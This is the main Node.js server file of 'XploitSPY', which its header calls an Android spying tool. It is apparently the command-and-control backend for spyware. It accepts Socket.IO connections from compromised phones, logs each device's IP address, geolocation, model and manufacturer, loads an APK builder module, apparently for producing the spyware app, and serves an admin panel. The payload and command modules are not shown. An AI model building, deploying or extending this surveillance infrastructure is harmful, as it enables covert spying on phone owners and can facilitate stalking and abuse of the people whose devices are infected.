/*
 *   XploitSPY
 *   An Android Spying Tool
 *   By Team XploitWizer
 */

const express = require('express'),
	app = express(),
	server = require('http').createServer(app),
	IO = require('socket.io')(server, {
		allowEIO3: true,
		cors: {
			origin: "*",
			methods: ["GET", "POST"]
		}
	}),
	path = require('path'),
	geoip = require('geoip-lite'),
	fetch = require('node-fetch'),
	CONST = require(path.join(__dirname, '/includes/const')),
	db = require(path.join(__dirname, '/includes/databaseGateway')),
	logManager = require(path.join(__dirname, '/includes/logManager')),
	clientManager = new (require(path.join(__dirname, '/includes/clientManager')))(db),
	apkBuilder = require(path.join(__dirname, '/includes/apkBuilder'));
port = process.env.PORT || CONST.web_port;

global.CONST = CONST;
global.db = db;
global.logManager = logManager;
global.app = app;
global.clientManager = clientManager;
global.apkBuilder = apkBuilder;

// spin up socket server
// let client_io = IO.listen(CONST.control_port);

// client_io.sockets.pingInterval = 30000;
IO.sockets.pingInterval = 30000;
IO.on('connection', (socket) => {
	socket.emit('welcome');
	let clientParams = socket.handshake.query;
	let clientAddress = socket.request.connection;

	let clientIP = clientAddress.remoteAddress.substring(clientAddress.remoteAddress.lastIndexOf(':') + 1);
	let clientGeo = geoip.lookup(clientIP);
	if (!clientGeo) clientGeo = {};

	clientManager.clientConnect(socket, clientParams.id, {
		clientIP,
		clientGeo,
		device: {
			model: clientParams.model,
			manufacture: clientParams.manf,
			version: clientParams.release,
		},
	});

	if (CONST.debug) {
		var onevent = socket.onevent;
		socket.onevent = function (packet) {
			var args = packet.data || [];
			onevent.call(this, packet); // original call
			packet.data = ['*'].concat(args);
			onevent.call(this, packet); // additional call to catch-all
		};

		socket.on('*', function (event, data) {
			console.log(event);
			console.log(data);
		});
	}
});

// get the admin interface online
// app.listen(CONST.web_port);
server.listen(port, async () => {
    let publicIp = 'localhost';
    try {
        let response = await fetch('https://api6.ipify.org');
        let ip = await response.text();
        if (ip && ip.trim()) {
            publicIp = ip.replace(/<[^>]*>?/gm, '').trim();
        }
    } catch (e) {
        try {
            let response2 = await fetch('https://api.ipify.org');
            let ip2 = await response2.text();
            if (ip2 && ip2.trim()) {
                publicIp = ip2.replace(/<[^>]*>?/gm, '').trim();
            }
        } catch (err) {
            try {
                let response3 = await fetch('https://ifconfig.me/ip');
                let ip3 = await response3.text();
                if (ip3 && ip3.trim()) {
                    publicIp = ip3.replace(/<[^>]*>?/gm, '').trim();
                }
            } catch (err3) {
                // fallback
            }
        }
    }

    let formattedIp = publicIp.includes(':') ? `[${publicIp}]` : publicIp;

    console.log(`========================================`);
    console.log(`XploitSPY Server Started Successfully!`);
    console.log(`URL:  http://${formattedIp}:${port}`);
    console.log(`Port: ${port}`);
    console.log(`========================================`);
});

app.set('view engine', 'ejs');
app.set('views', path.join(__dirname, '/assets/views'));
app.use(express.static(__dirname + '/assets/webpublic'));
app.use(require(path.join(__dirname, '/includes/expressRoutes')));
